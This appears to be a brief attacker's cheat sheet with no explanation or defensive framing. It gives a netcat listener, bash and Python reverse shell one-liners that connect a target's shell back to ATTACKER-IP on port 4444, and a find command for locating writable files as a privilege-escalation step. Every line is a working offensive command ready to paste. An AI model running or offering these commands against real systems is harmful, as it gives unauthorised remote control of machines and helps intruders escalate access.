
Reverse Shell setup using BASH:

	Attacker:
		nc -lvnp 4444
	Target:
		bash -i >& /dev/tcp/ATTACKER-IP/4444 0>&1
		OR
		bash -c 'bash -i >& /dev/tcp/IP/4444 0>&1'

Reverse Shell setup using PYTHON:

	Attacker:
		nc -lvnp 4444
	Target:
		[[python3 -c 'import socket,subprocess,os; s=socket.socket(); s.connect(("ATTACKER-IP",4444)); os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2); subprocess.call(["/bin/sh"])']]

Finding what files the user can write to:

	find / -type f -not -path "/proc/*" -not -path "/sys/*" -not -path "/home/death/*" -writable 2>/dev/null